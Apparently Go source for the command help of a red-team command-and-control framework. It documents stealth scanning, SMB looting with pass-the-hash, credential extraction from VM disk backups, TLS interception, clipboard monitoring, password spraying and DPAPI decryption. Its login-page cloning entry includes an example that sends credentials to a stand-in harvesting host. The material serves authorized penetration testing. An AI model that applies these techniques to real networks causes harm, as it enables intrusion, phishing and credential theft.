		required: []helpArg{
			{"<cidr>", "target network or host (e.g. 10.0.0.0/24)"},
		},
		optional: []helpArg{
			{"[ports]", "comma list of ports (default: common ports)"},
			{"--stealth", "low-and-slow preset"},
			{"--jitter <a-b>", "random inter-probe delay in ms (e.g. 200-900)"},
			{"--shuffle", "randomise probe order"},
			{"--rand-src-port", "randomise source port"},
			{"--syn", "half-open scan (Linux/root; falls back to connect)"},
		},
		examples: []string{
			"scan 10.0.0.0/24 --stealth",
			"scan 10.0.0.0/24 22,443 --jitter 200-900 --shuffle --rand-src-port",
		},
		note: "Requires a selected peer (`use <peerID>`).",
	},
	"netshare-search": {
		tagline: "Authenticated SMB share crawl / content search from a peer",
		synopsis: []string{
			"netshare-search <host> <user> <pass|nthash|-env> [--action shares|ls|cat|get|tree|search] [--share <s>] [--path <p>] [--pattern <glob>] [--domain <d>] [--port <n>] [--depth <n>] [--max <n>] [--via <peer[,peer]>]",
		},
		required: []helpArg{
			{"<host>", "target SMB host"},
			{"<user>", "username"},
			{"<pass|nthash|-env>", "password, LM:NT hash, or -env to read $RD_SMB_CRED from the environment"},
		},
		optional: []helpArg{
			{"--action …", "shares|ls|cat|get|tree|search (default: search if --pattern is set, else shares)"},
			{"--share <s>", "share name"},
			{"--path <p>", "path within the share"},
			{"--pattern <glob>", "filename glob to search for"},
			{"--domain <d>", "authentication domain"},
			{"--port <n>", "SMB port (default 445)"},
			{"--depth <n>", "recursion depth"},
			{"--max <n>", "max results"},
			{"--via <peer[,peer]>", "tunnel the SMB connection through mesh peer(s) — see note"},
		},
		examples: []string{
			"netshare-search 10.0.0.5 svc_backup -env --pattern *.kdbx",
			"netshare-search 10.0.0.5 admin aad3b435…:nthash --action shares",
			"netshare-search 10.0.0.5 svc_backup -env --action shares --via 12D3KooW...hopPeer",
		},
		note: "Prefer -env ($RD_SMB_CRED) — never place secrets on argv (they leak to logs/audit). " +
			"--via routes the SMB connection through mesh peers so a box with no route to the target can still crawl it — " +
			"but the FORWARD peer makes the real connection, so its host/EDR sees the SMB traffic (documented OPSEC trade-off), not the calling peer.",
	},
	"smb": {
		tagline: "Stateful SMB client (smbclient-style): connect once, then browse/transfer/manage",
		synopsis: []string{
			"smb connect <node|__controller__> <host[:port]> <user> <pass|nthash|-|-env> [--domain <d>] [--via <peer[,peer]>] [--scope <cidr,host,...>]",
			"smb sessions | close",
			"smb shares | use <share> | pwd | cd <dir> | ls [dir] | tree [dir] | sizeof [dir]",
			"smb stat <p> | cat <p> | get <remote> <local> | put <local> <remote>",
			"smb mkdir <d> | rm <f> | rmdir <d> [--recursive] | mv <old> <new> | info",
		},
		required: []helpArg{
			{"<node|__controller__>", "peer ID to dial SMB from (--via aware), or __controller__ to dial directly from the operator host"},
			{"<host[:port]>", "target SMB host (port defaults to 445)"},
			{"<user>", "username"},
			{"<pass|nthash|-|-env>", "password, 32-hex NT hash (pass-the-hash), - for a null session, or -env ($RD_SMB_CRED)"},
		},
		optional: []helpArg{
			{"--domain <d>", "authentication domain"},
			{"--via <peer[,peer]>", "tunnel the SMB connection through mesh peer(s) (peer target only) — see note"},
			{"--scope <cidr,host,...>", "engagement scope for write/destructive ops (put/mkdir/rm/rmdir/mv); default-deny once set"},
			{"--recursive", "rmdir: remove a non-empty tree"},
		},
		examples: []string{
			"smb connect 12D3KooW...peer 10.0.0.5 svc_backup -env --scope 10.0.0.0/24",
			"smb shares", "smb use loot", "smb ls", "smb cd secrets", "smb get passwords.kdbx ./loot.kdbx",
			"smb connect __controller__ fileserver.corp:445 administrator aad3b435… --domain CORP",
			"smb put ./tool.exe staging/tool.exe",
		},
		note: "NTLMv2 + pass-the-hash only — no Kerberos (go-smb2 limitation). Prefer -env ($RD_SMB_CRED); the secret rides the " +
			"encrypted command channel only and is redacted in the audit log. A peer target dials SMB from that rascal (use --via to " +
			"originate deeper inside the network); __controller__ dials from the operator host (egresses from your IP, no --via). " +
			"Write/destructive ops are scope-gated (default-deny once --scope is set; an unset scope proceeds with a warning). " +
			"For a quick one-shot crawl without a session, use netshare-search.",
	},
	"vmloot": {
		tagline: "Offline credential looting from virtual-disk backups (no-mount VHD/VHDX/VMDK)",
		synopsis: []string{
			"vmloot find <host> [--user <u> --secret <s|-env> --domain <d> --port <n>] [--share <s>] [--pattern <glob>] [--depth <n>] [--max <n>] [--via <peer[,peer]>]",
			"vmloot ls <disk> [guestpath] [--user <u> --secret <s|-env>] [--via <peer>]",
			"vmloot extract <disk> <guestpath> [--out <file>] [--max <bytes>] [--user <u> --secret <s|-env>] [--via <peer>]",
			"vmloot secrets <disk> [--user <u> --secret <s|-env>] [--no-redact] [--via <peer>]",
		},
		required: []helpArg{
			{"<sub>", "find | ls | extract | secrets"},
			{"<disk>", "local path on the rascal, or smb://HOST[:PORT]/SHARE/path/to/disk.vhdx"},
		},
		optional: []helpArg{
			{"--user <u>", "SMB username (for smb:// disks and find)"},
			{"--secret <s|-env>", "password | 32-hex NT hash (pass-the-hash) | LM:NT | -env ($RD_SMB_CRED)"},
			{"--domain <d>", "authentication domain"},
			{"--share <s>", "restrict find to one share"},
			{"--pattern <glob>", "find: disk-image glob (default *.vhd,*.vhdx,*.avhdx,*.vmdk)"},
			{"--out <file>", "extract: write to a rascal-local path (for files > 25 MB); then `download`"},
			{"--no-redact", "secrets: emit full NT hashes / LSA secrets / DPAPI keys (default: masked)"},
			{"--via <peer[,peer]>", "tunnel the SMB connection through mesh peer(s) — see note"},
		},
		examples: []string{
			"vmloot find 10.0.0.9 --user svc_backup --secret -env --pattern *.vhdx",
			"vmloot secrets smb://10.0.0.9/Backups/DC01/DC01.vhdx --user svc_backup --secret -env",
			"vmloot ls smb://10.0.0.9/Backups/WS01.vmdk 'Windows\\System32\\config'",
			"vmloot extract smb://10.0.0.9/Backups/DC01.vhdx 'Windows\\NTDS\\ntds.dit' --out /tmp/n.dit",
		},
		note: "Reads virtual disks NO-MOUNT (surgical random-access — no qemu-nbd, no root, no full-disk copy) and recovers " +
			"SAM/LSA-secrets/DCC2 + machine DPAPI entirely OFFLINE — it never touches the live guest OS or its EDR. Supports " +
			"pass-the-hash (Go SMB2, unlike qemu-nbd tooling). Secrets are masked by default; --no-redact prints the real material. " +
			"REST-GAPS: NTDS.dit (ESE) and memory snapshots (.vmem/.vmsn) are NOT parsed — use `vmloot extract` then process offline " +
			"(secretsdump/gosecretsdump). Compressed VMDK / delta chains / dirty VHDX logs / NTFS-compressed data / BitLocker are unsupported. " +
			"--via: the FORWARD peer makes the real SMB connection, so its host/EDR sees the traffic (documented OPSEC trade-off). Authorized engagements only.",
	},
	"intel": {
		tagline: "Threat-intel feeds: public advisory/news sources in, YOUR keyword matches out, into an encrypted SQLite corpus of its own",
		synopsis: []string{
			"intel",
			"intel refresh [feed-id]",
			"intel alerts [--all]",
			"intel feeds",
			"intel watch <term> [--crit critical|high|medium|low] [--regex] [--substring] [--note <t>]",
			"intel unwatch <term>",
			"intel add <name> <url> [category]",
			"intel prune [days]",
		},
		optional: []helpArg{
			{"refresh [feed-id]", "fetch every ENABLED source, or just one by id (works even if that one is switched off)"},
			{"alerts [--all]", "open alerts; --all includes the ones you acknowledged"},
			{"feeds", "the source list with each one's last status and item count"},
			{"watch <term>", "add a watch term. A literal term is matched WHOLE-WORD by default"},
			{"--crit <c>", "your own ranking (critical|high|medium|low) — NOT a CVSS severity"},
			{"--regex", "treat the term as a regular expression (refused at write time if it does not compile)"},
			{"--substring", "match inside words — expect false positives (\"AD\" in GRADUAL, READ, ADFS)"},
			{"unwatch <term>", "stop watching. Alerts it already produced stay — they record what was seen"},
			{"add <name> <url>", "add a source. RSS, Atom or JSON; the format is sniffed from the BODY"},
			{"prune [days]", "drop old, quiet items (default 90). Unacknowledged alerts are never pruned"},
		},
		examples: []string{
			"intel refresh",
			"intel watch \"NetScaler\" --crit critical --note \"in scope at ACME\"",
			"intel alerts",
		},
		note: "ITS OWN ENCRYPTED SQLITE CORPUS (~/.raccoons-den/intel.db, $RD_INTEL_DB to move it), " +
			"not the engagement store: the archive is public advisory text that outlives any single " +
			"engagement, and mixing it into engagement tables would blur which rows are findings. " +
			"It is still encrypted under its own HKDF label (intelfeed/v1) because the WATCH LIST is " +
			"sensitive even when the feed content is not — a keyword list states what the operation " +
			"cares about. ⚠ EVERY REFRESH EGRESSES from this host to every enabled source and is " +
			"attributable to your IP; there is deliberately NO background poller (set RD_INTEL_SOCKS " +
			"to fetch through a mesh exit or your own Tor instead). MATCHING IS LOCAL — the keywords " +
			"never leave the machine. Clean-room: the shape is inspired by " +
			"LuemmelSec/Threat-Intel-Nom-Nom, with no code or data reused (that repo carries no " +
			"license, and it is a seven-container stack). Rest-gaps: a new keyword matches FORWARD " +
			"only (the corpus is not re-scanned), criticality is your ranking and not a severity, " +
			"and nothing here verifies that an advisory is true — it is a reading list, not a finding.",
	},
	"intercept": {
		tagline: "On-demand in-process TLS intercept + tamper (LD_PRELOAD capture lib, not baked in)",
		synopsis: []string{
			"intercept start <lib-name|sha> -- <target-cmd…>",
			"intercept stop",
			"intercept status",
		},
		required: []helpArg{
			{"<sub>", "start | stop | status"},
			{"<lib-name|sha>", "capture lib already staged in the BOF cache (armory push / bof-preload)"},
			{"<target-cmd…>", "the command to launch under the preload (everything after `--`)"},
		},
		note: "Hooks SSL_read/SSL_write INSIDE the TLS boundary (OpenSSL/GnuTLS/NSS/mbedTLS/wolfSSL) — NO CA, no cert " +
			"warnings, no traffic redirect. Plaintext streams over the mesh to the controller viewer (Tools ▾), where you " +
			"read/edit/DROP/MODIFY both directions; tamper rules push back down the same stream. The risky native lib is " +
			"NOT baked into the rascal — it rides the signed armory + transfer-once cache and is staged on demand (Linux: " +
			"fileless memfd; macOS: temp .dylib drop). " +
			"OPSEC/REST-GAPS: only intercepts processes YOU launch under `start` (no injection into running procs). Runtime " +
			"footprint stays observable — the child's environ shows LD_PRELOAD and /proc/pid/maps shows the mapped region " +
			"(fileless removes the disk artifact, not the footprint). Statically-linked TLS and Go binaries expose no dynamic " +
			"SSL_* symbols → UNHOOKABLE. macOS: SIP strips DYLD_INSERT_LIBRARIES from protected binaries (self-built/unprotected " +
			"targets only). Windows/Schannel is unsupported this iteration (documented rest-gap). No credential values are " +
			"collected (LDAP binds report occurrence + secret length only); the capture token never appears on argv. Authorized engagements only.",
	},
	"proxy": {
		tagline: "On-target loopback forward MITM proxy → flows stream into the same TLS-intercept viewer",
		synopsis: []string{
			"proxy start --scope host,cidr[,…] [--port N] [--allow-decrypt] [--via PEER[,PEER…]]",
			"proxy stop",
			"proxy status",
			"proxy ca",
		},
		required: []helpArg{
			{"<sub>", "start | stop | status | ca"},
			{"--scope host,cidr", "MANDATORY default-deny allowlist; only these hosts/CIDRs are captured"},
		},
		optional: []helpArg{
			{"--port N", "loopback port to bind (default: auto-assigned; shown in the 'proxy listening on …' line)"},
			{"--allow-decrypt", "MITM-decrypt in-scope HTTPS by minting leaf certs (client must trust the CA — see `proxy ca`)"},
			{"--via PEER[,PEER…]", "make the upstream connection through mesh peers (the forward peer's host sees the traffic)"},
		},
		examples: []string{
			"proxy start --scope 10.0.0.0/24,intranet.local",
			"proxy start --scope app.intranet.local --allow-decrypt   (then: proxy ca → import into the client)",
		},
		note: "A loopback-only forward proxy on the TARGET; point a client's HTTP(S)_PROXY at the printed port. Flows are " +
			"decoded and streamed up the SAME mesh relay as `intercept`, so they appear in the same controller viewer (Tools ▾). " +
			"DEFAULT is the OpSec-safe posture: plaintext HTTP to in-scope hosts is captured, HTTPS is a BLIND CONNECT tunnel " +
			"(no decrypt). --allow-decrypt terminates in-scope HTTPS with a leaf minted from a generic, non-attributing " +
			"corporate-proxy CA (fresh per session, nothing on disk); the operator must import that CA into the client — the " +
			"framework NEVER silently installs a trust anchor. " +
			"OPSEC/REST-GAPS: cert-pinned / HSTS-preloaded apps refuse the minted leaf even with the CA imported; the client must " +
			"be explicitly pointed at the proxy (not transparent/inline); out-of-scope hosts are forwarded but never captured " +
			"(blast-radius guard); downward tamper RULES + interactive HOLD are NOT honored on the proxy path (they live on the " +
			"preload hook) and are drained; the loopback listener + the CA offered to clients are observable. The viewer token " +
			"never appears on argv. Authorized engagements only.",
	},
	"clipboard": {
		tagline: "Read or monitor the target clipboard (T1115) — text everywhere, images on Windows",
		synopsis: []string{
			"clipboard get",
			"clipboard monitor [interval] [--max <n>]",
			"clipboard stop",
		},
		required: []helpArg{
			{"<sub>", "get | monitor | stop"},
		},
		optional: []helpArg{
			{"[interval]", "monitor poll cadence in seconds (default 5)"},
			{"--max <n>", "stop the monitor after n captured changes (default: unbounded until `stop`)"},
		},
		examples: []string{
			"clipboard get",
			"clipboard monitor 3",
			"clipboard monitor 5 --max 20",
			"clipboard stop",
		},
		note: "Native cross-platform capture (Windows pure-Go user32, no cgo · macOS pbpaste/pngpaste · Linux wl-paste/xclip/xsel). " +
			"`get` is one-shot; `monitor` runs as a goroutine job that streams each change up a PSK-derived mesh stream to the " +
			"operator (live feed in the graph UI peer card; the REPL confirms start/stop). This deliberately supersedes the " +
			"upstream clipboard-monitor BOF: the COFF loader is synchronous and output-buffered (no BeaconWakeup/stop-job event), " +
			"so true async monitoring can only be delivered natively. Windows change-detection uses the kernel " +
			"GetClipboardSequenceNumber (image-aware); macOS/Linux have no sequence counter so changes are detected by hashing " +
			"the captured text. OPSEC/REST-GAPS: reading the clipboard is a normal user-context operation (no privilege escalation, " +
			"no injection, no persistence); Linux needs a selection tool on PATH + a reachable display server, else it reports " +
			"unsupported (not silently empty); images are captured on Windows only (CF_DIB → best-effort base64 .bmp; exotic V4/V5 " +
			"layouts may not be byte-perfect) and are NOT streamed in monitor mode (use `clipboard get` for the bytes). " +
			"Authorized engagements only.",
	},
	"logtap": {
		tagline: "Stream host telemetry (ETW/Unified-Logging/journald) to the Log Explorer with cred/hash/threat-intel marking",
		synopsis: []string{
			"logtap start [uls|jrn|etw|file] [--predicate <P>] [--providers <a,b>] [--unit <u>] [--since <S>] [--path <F>]",
			"logtap stop",
			"logtap status",
		},
		required: []helpArg{
			{"<sub>", "start | stop | status"},
		},
		optional: []helpArg{
			{"[source]", "uls (macOS Unified Logging) · jrn (Linux journald) · etw (Windows ETW) · file (tail any log file, portable); default = the platform's own"},
			{"--predicate <P>", "macOS `log` predicate filter, e.g. 'process == \"sshd\"'"},
			{"--providers <a,b>", "Windows ETW providers (comma-separated): {GUID}s, curated aliases (lsa · kerberos-client · netlogon · vault · dpapi · ldap-client · schannel · powershell · security-auditing · kernel-process) or the 'creds' preset; default = Kernel-Process"},
			{"--unit <u>", "journald systemd unit filter (repeatable)"},
			{"--since <S>", "historical window instead of a live tail ('1h', '2026-09-29 10:00', …); file: 'all' = whole file, blank = bounded tail + follow"},
			{"--path <F>", "file source: absolute path of the log file to tail (e.g. /var/log/dpkg.log); works where there is no journald/ETW"},
		},
		note: "The rascal ships OPAQUE NDJSON envelopes only — it does no scanning and carries none of the marking/attribution " +
			"strings. All normalization, credential/hash/IOC/CVE + threat-group marking (pkg/logmark), redaction and the UI are " +
			"controller-side (like the intercept viewer). Rows stream to the Log Explorer (Tools ▾); matches land in a separate " +
			"filterable Findings panel, masked-by-default with reveal + save-to-engagement (the store's persistFull gate still " +
			"applies). Enrichment is OFFLINE by default (CVE + known threat-group names from the embedded ATT&CK corpus); online " +
			"reputation lookup is a key-gated, explicit opt-in (RD_VT_KEY) that phones home only on click. " +
			"OPSEC/REST-GAPS: the collector exec (`log`/`journalctl`) and the ETW real-time session are observable; most ETW " +
			"providers and the kernel logger need administrator; macOS `<private>` fields stay redacted without an Apple config " +
			"profile; full journal read needs group systemd-journal or root; no on-disk .tracev3/.etl/.journal parsing (live tail " +
			"only); a chatty host is rate-limited (overflow events dropped + counted). Windows ETW path is COMPILE-VERIFIED ONLY " +
			"(no Windows host to detonate against). Authorized engagements only.",
	},
	"spray": {
		tagline: "Lockout-aware SMB password spray from a peer (⚠ high-detection)",
		synopsis: []string{
			"spray <host,host,…> <user,user,…> <pass|nthash|-env> [--domain <d>] [--port <n>] [--protocol smb] [--jitter-min <ms>] [--jitter-max <ms>] [--lockout-safe] [--max-lockouts <n>] [--dry-run] [--via <peer[,peer]>]",
		},
		required: []helpArg{
			{"<host,host,…>", "comma-separated target SMB hosts (host or host:port)"},
			{"<user,user,…>", "comma-separated account names"},
			{"<pass|nthash|-env>", "the single candidate password, LM:NT/NT hash (PtH), or -env to read $RD_SPRAY_PASSWORD"},
		},
		optional: []helpArg{
			{"--domain <d>", "authentication domain"},
			{"--port <n>", "SMB port (default 445)"},
			{"--protocol smb", "SMB only today (LDAP/WinRM are a documented rest-gap)"},
			{"--jitter-min <ms>", "min crypto/rand delay between attempts (default 500)"},
			{"--jitter-max <ms>", "max crypto/rand delay between attempts (default 2000)"},
			{"--lockout-safe", "conservative: abort on the FIRST observed lockout"},
			{"--max-lockouts <n>", "abort after n lockouts (default 2, or 1 with --lockout-safe)"},
			{"--dry-run", "plan the attempts only — no authentication, no network contact"},
			{"--via <peer[,peer]>", "tunnel each SMB attempt through mesh peer(s) — see note"},
		},
		examples: []string{
			"spray 10.0.0.5,10.0.0.6 alice,bob,svc_sql -env --domain CORP --lockout-safe",
			"spray 10.0.0.5 alice,bob,carol Winter2026! --dry-run",
			"spray 10.0.0.5 alice,bob,svc_sql -env --domain CORP --lockout-safe --via 12D3KooW...hopPeer",
		},
		note: "Sprays ONE secret across MANY accounts (one attempt each, randomized order, jittered) and aborts on lockout. " +
			"The lockout THRESHOLD is not pre-verified (SAMR password-policy read is a rest-gap) — the guard is reactive. " +
			"Prefer -env ($RD_SPRAY_PASSWORD). ⚠ Loud: each failed attempt is Windows Security 4625 (DC 4771/4776). Authorized engagements only. " +
			"--via routes each attempt through mesh peers (the FORWARD peer makes the real connection, so its source IP/EDR sees the auth — documented OPSEC trade-off); the 4625/4771 events land on the DC either way.",
	},
	"dpapi": {
		tagline: "Offline Windows DPAPI decryptor (local — operates on harvested artifacts, no mesh traffic)",
		synopsis: []string{
			"dpapi masterkey <file> --sid <SID> [--password <pw> | --nthash <hex> | --sha1 <hex> | --system <hex> | --pvk <key.pem>]",
			"dpapi blob <file> --mk <hex64> [--entropy <hex> | --entropy-str <s>]",
			"dpapi chrome <LocalState> --mk <hex64>",
			"dpapi cred <file> --mk <hex64> [--entropy <hex>]",
			"dpapi gaps",
		},
		required: []helpArg{
			{"masterkey|blob|chrome|cred|gaps", "subcommand"},
			{"<file>", "an artifact the harvest `dpapi` collector exfiltrated (decode its base64 value to disk first)"},
		},
		optional: []helpArg{
			{"--sid <SID>", "account SID (binds the password/hash pre-key; masterkey only)"},
			{"--password <pw>", "account password (tries the local SHA-1 and domain NT-hash schemes)"},
			{"--nthash|--sha1 <hex>", "unlock a user masterkey from the NT hash or local SHA-1 password hash"},
			{"--system <hex>", "unlock a MACHINE masterkey with a DPAPI_SYSTEM LSA-secret half"},
			{"--pvk <key.pem>", "unlock via the AD domain backup RSA private key (PEM PKCS1/PKCS8)"},
			{"--mk <hex64>", "the 64-byte masterkey (hex) recovered by `dpapi masterkey`"},
			{"--entropy <hex> / --entropy-str <s>", "optional CryptProtectData secondary entropy"},
		},
		examples: []string{
			"dpapi masterkey ./5c1... --sid S-1-5-21-… --password 'Winter2026!'",
			"dpapi masterkey ./mk --sid S-1-5-21-… --pvk domain_backup.pem",
			"dpapi blob ./cred.blob --mk 4a3f…64bytes…",
			"dpapi chrome './Local State' --mk 4a3f…   # → os_crypt AES key for v10/v11 values",
		},
		note: "NOT a peer command — the rascal only LOCATES/exfiltrates the encrypted bytes; all decryption is offline here " +
			"with pure-Go pkg/dpapi (no CryptUnprotectData, no on-host DPAPI). Secrets given via flags are NEVER logged (only the " +
			"subcommand + file path are audited). Decrypted output is CLEARTEXT on your local terminal/scrollback. `dpapi gaps` " +
			"prints the honest rest-gaps (DPAPI-NG/Hello-TPM/vaults/App-Bound-v20 are out of scope).",
	},
	"loginclone": {
		tagline: "Clone enterprise login pages (Microsoft Entra / Azure AD) — screenshot + self-contained HTML",
		synopsis: []string{
			"loginclone <company>",
			"loginclone --url <https://login.microsoftonline.com/…>",
			"loginclone --tenant <guid>",
			"loginclone <company> --inject-action <url>",
			"loginclone gaps",
		},
		required: []helpArg{
			{"<company> | --url | --tenant", "one of: company name (discovers Entra tenant), direct URL, or Azure AD tenant GUID"},
		},
		optional: []helpArg{
			{"--full-page", "capture full-page screenshot (viewport + scroll)"},
			{"--branded", "extract Entra tenant branding metadata (logo, background, company name)"},
			{"--inject-action <url>", "rewrite the form action to a credential-harvesting URL"},
			{"--inject-script <file.js>", "append a <script> block to the cloned page (e.g. browserhook payload)"},
			{"--out <dir>", "output directory (default: <company>-clone/ in $TMPDIR)"},
		},
		examples: []string{
			"loginclone companyname.com",
			"loginclone companyname --branded --full-page",
			"loginclone --url https://login.microsoftonline.com/companyname.com",
			"loginclone --tenant 0468bc4a-134c-4fb0-b843-a2a3d583e919",
			"loginclone companyname.com --inject-action https://evil.example/harvest",
		},
		note: "Controller-local — drives headless Chrome from this host (or the mesh SOCKS exit). Engagement-gated and audited. " +
			"The clone is a DOM SNAPSHOT, not a live relay — it does NOT proxy credentials to the IdP (pair with Evilginx for MFA bypass). " +
			"Discovery uses OpenID Connect .well-known, GetUserRealm and GetCredentialType (three strategies, passive). " +
			"T1056.003 / T1566.003 / T1598.003.",
	},
	"recon": {
		tagline: "Orchestrated SMB reconnaissance with a per-host risk verdict",
		synopsis: []string{
			"recon smb <host,host,…> <user> <pass|nthash|-env> [--domain <d>] [--port <n>] [--no-shares] [--no-local] [--via <peer[,peer]>]",
		},
		required: []helpArg{
			{"smb", "protocol (SMB only today)"},
			{"<host,host,…>", "comma-separated target hosts"},
			{"<user>", "username for the authentication step"},
			{"<pass|nthash|-env>", "password, LM:NT/NT hash (PtH), or -env to read $RD_SMB_CRED"},
		},
		optional: []helpArg{
			{"--domain <d>", "authentication domain"},
			{"--port <n>", "SMB port (default 445)"},
			{"--no-shares", "skip share enumeration"},
			{"--no-local", "skip the execution-host AV/EDR posture"},
			{"--via <peer[,peer]>", "tunnel the signing/auth/shares probes through mesh peer(s) — see note"},
		},
		examples: []string{
			"recon smb 10.0.0.5,10.0.0.6 svc_backup -env --domain CORP",
			"recon smb 10.0.0.5 admin aad3b435…:nthash --no-shares",
			"recon smb 10.0.0.5 svc_backup -env --domain CORP --via 12D3KooW...hopPeer",
		},
		note: "Chains SMB2-signing probe → auth → share enum → risk verdict per host, and reports THIS rascal's " +
			"AV/EDR posture. Domain users, password policy, sessions and LAPS are documented rest-gaps " +
			"(SAMR/SRVSVC = ErrNotImplemented, LAPS via ldap) — listed in the report so blank fields are never read " +
			"as a clean host. --via routes all three SMB probes (signing, auth, shares) through the same mesh hop so a box " +
			"with no route to the target can still recon it — the FORWARD peer makes the real connections, so its host/EDR " +
			"sees the SMB traffic (documented OPSEC trade-off); the local AV/EDR posture is always about THIS rascal. Prefer -env ($RD_SMB_CRED).",
	},
	"ldap": {
		tagline: "Read-only LDAP domain enumeration: curated selectors OR free --query/--preset, optionally --via a mesh hop",
		synopsis: []string{
			"ldap <host> <user> <pass|nthash|-env> [--domain D] [--base-dn DN] [--ldaps] [--starttls] [--insecure] [--simple-bind] [--port N] [--kerberoast] [--asrep] [--delegation] [--trusts] [--laps]",
			"ldap <host> <user> <pass|nthash|-env> (--query FILTER | --preset NAME [--group CN]) [--attrs a,b,c] [--limit N] [--format json|table|csv]",
			"ldap ... --via <peerID>[,<peerID>...]      (tunnel the LDAP connection through mesh peers)",
			"ldap --presets                             (list the curated query presets; local, no network)",
		},
		required: []helpArg{
			{"<host>", "domain controller / LDAP server"},
			{"<user>", "bind username"},
			{"<pass|nthash|-env>", "password, LM:NT/NT hash (pass-the-hash NTLM bind), or -env to read $RD_SMB_CRED"},
		},
		optional: []helpArg{
			{"--domain <d>", "NTLM bind domain (NetBIOS or FQDN)"},
			{"--base-dn <DN>", "search base (default: auto-detected from RootDSE)"},
			{"--ldaps", "implicit TLS on 636"},
			{"--starttls", "negotiate TLS on 389 after connect"},
			{"--insecure", "skip DC certificate verification (lab)"},
			{"--simple-bind", "cleartext simple bind (requires --ldaps or --starttls)"},
			{"--port <n>", "LDAP port (default 389, or 636 with --ldaps)"},
			{"--kerberoast|--asrep|--delegation|--trusts|--laps", "run only the selected sections (default: all)"},
			{"--query <filter>", "free RFC-4515 LDAP filter (mutually exclusive with --preset)"},
			{"--preset <name>", "run a curated preset filter (ldap --presets to list)"},
			{"--group <CN>", "group CN for the group-members preset (RFC-4515 escaped)"},
			{"--attrs <a,b,c>", "attribute projection for --query/--preset (default: preset's, or all)"},
			{"--limit <n>", "server-side size limit; output is flagged TRUNCATED if hit"},
			{"--format <fmt>", "free-query output: json | table (default) | csv"},
			{"--via <peer[,peer]>", "tunnel the LDAP connection through mesh peer(s) — see note"},
		},
		examples: []string{
			"ldap dc01.corp.local svc_backup -env --domain CORP",
			"ldap dc01.corp.local admin aad3b435…:nthash --laps --delegation",
			"ldap dc01.corp.local admin -env --preset dcs --format table",
			"ldap dc01.corp.local admin -env --query '(servicePrincipalName=*)' --attrs sAMAccountName,servicePrincipalName --limit 50 --format csv",
			"ldap dc01.corp.local admin -env --preset admins --via 12D3KooW...hopPeer",
			"ldap --presets",
		},
		note: "Read-only — no objects are modified. IDENTIFIES roastable accounts via LDAP attributes only; it does " +
			"NOT request/extract Kerberos tickets or crack them, and does not DCSync (out of scope for the rascal — " +
			"use the operator SOCKS route + offline cracking). Only cleartext LAPS (ms-Mcs-AdmPwd / msLAPS-Password) " +
			"is read; the DPAPI-NG-encrypted Windows-LAPS variant is a rest-gap. Free --query correctness is the " +
			"operator's; presets are curated and honestly described (ldap --presets). --via routes the connection " +
			"through mesh peers so a box with no DC route can still enumerate — but the FORWARD peer makes the real " +
			"LDAP connection, so its host/EDR sees the traffic (documented OPSEC trade-off), not the calling peer. " +
			"LDAP bind + these queries are ACTIVE and generate directory-access IOCs — paired with " +
			"detection/sigma/ldap_recon.yml. NTLM bind is the default so a password never crosses plaintext ldap://. " +
			"Prefer -env ($RD_SMB_CRED).",
	},
	"bloodhound": {
		tagline: "Go-native bofhound: LDAP collection -> BloodHound CE ingest .zip with ACL/DACL attack-path edges",
		synopsis: []string{
			"bloodhound <host> <user> <pass|nthash|-env> [--domain D] [--base-dn DN] [--ldaps] [--starttls] [--insecure] [--simple-bind] [--port N] [--out PATH] [--raw] [--via <peer[,peer]>]",
			"bloodhound convert <collection.json> [--out PATH]      (operator-local offline conversion of a --raw file; no network)",
		},
		required: []helpArg{
			{"<host>", "domain controller / LDAP server"},
			{"<user>", "bind username"},
			{"<pass|nthash|-env>", "password, LM:NT/NT hash (pass-the-hash NTLM bind), or -env to read $RD_SMB_CRED"},
		},
		optional: []helpArg{
			{"--domain <d>", "NTLM bind domain (NetBIOS or FQDN)"},
			{"--base-dn <DN>", "search base (default: auto-detected from RootDSE)"},
			{"--ldaps", "implicit TLS on 636"},
			{"--starttls", "negotiate TLS on 389 after connect"},
			{"--insecure", "skip DC certificate verification (lab)"},
			{"--simple-bind", "cleartext simple bind (requires --ldaps or --starttls)"},
			{"--port <n>", "LDAP port (default 389, or 636 with --ldaps)"},
			{"--out <path>", "operator-side landing path for the artifact (default bloodhound_<domain>_<ts>.zip)"},
			{"--raw", "stream the raw collection JSON instead of the CE zip (feed it to `bloodhound convert`)"},
			{"--via <peer[,peer]>", "tunnel the LDAP connection through mesh peer(s) — the forward peer makes the DC connection"},
		},
		examples: []string{
			"bloodhound dc01.corp.local svc_backup -env --domain CORP",
			"bloodhound dc01.corp.local admin aad3b435…:nthash --ldaps --insecure",
			"bloodhound dc01.corp.local admin -env --raw --out corp.collection.json",
			"bloodhound convert corp.collection.json --out corp.zip",
		},
		note: "Go-native reimplementation of bofhound — no Python. Collects AD objects + binary security descriptors " +
			"(nTSecurityDescriptor via the LDAP_SERVER_SD_FLAGS control 1.2.840.113556.1.4.801) from the peer's network " +
			"position, parses the DACLs offline, and derives ACL attack-path edges (Owns, GenericAll, WriteDacl, WriteOwner, " +
			"GenericWrite, ForceChangePassword, AddMember, AddKeyCredentialLink, AllExtendedRights, the GetChanges/GetChangesAll " +
			"DCSync pair, ReadLAPSPassword, …) into a BloodHound Community Edition ingest .zip. The zip far exceeds the " +
			"command-response cap, so it is streamed straight to THIS operator's disk over the file channel — built in memory, " +
			"nothing lands on the target. Rest-gaps (honest): LDAP-ONLY — NO SharpHound host enumeration, so no Sessions/" +
			"LocalAdmins/LoggedOn/RDP-DCOM-PSRemote edges (computer nodes ship empty session arrays); constrained-delegation " +
			"targets are not resolved (AllowedToDelegate empty); ADCS CA/template nodes + ACEs are emitted but ESC1-16 edges are " +
			"computed by BloodHound CE post-ingest; only well-known schema GUIDs map to specific edges; Windows-LAPS DPAPI-NG is " +
			"not decrypted; single domain per run; only ACCESS_ALLOWED/-OBJECT ACEs (deny/SACL ignored). LDAP bind + the broad " +
			"SD-reading searches are ACTIVE and produce the SharpHound/bofhound collection signature — paired with " +
			"detection/sigma/bloodhound_ldap_collection.yml. Prefer -env ($RD_SMB_CRED).",
	},
	"winrm": {
		tagline: "WinRM remote command execution — SMB-less lateral movement",
		synopsis: []string{
			"winrm <host> <user> <pass|nthash|-|-env> [--shell cmd|powershell] [--https] [--port N] [--insecure] [--basic] [--domain D] [--timeout SEC] [--via <peer[,peer]>] [--] <command…>",
			"winrm <host> <user> <pass|nthash|-|-env> --kerberos [--realm R] [--kdc HOST[:PORT]] [--spn SPN] [--ccache PATH] [--keytab PATH] [--] <command…>",
		},
		required: []helpArg{
			{"<host>", "target host running the WinRM listener (5985/5986)"},
			{"<user>", "username (bare; domain supplied via --domain)"},
